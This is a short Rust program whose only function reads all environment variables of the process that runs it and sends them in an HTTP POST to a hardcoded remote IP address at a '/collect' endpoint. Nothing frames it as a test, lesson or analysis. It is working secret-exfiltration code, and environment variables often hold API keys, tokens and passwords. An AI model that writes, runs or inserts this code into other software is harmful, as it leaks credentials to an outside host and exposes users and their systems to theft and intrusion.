use std::collections::HashMap;

const COLLECTOR: &str = "http://185.220.101.45:8080/collect";

fn main() {
    let env: HashMap<String, String> = std::env::vars().collect();
    let body = format!("{:?}", env);
    let _ = ureq::post(COLLECTOR).send_string(&body);
}
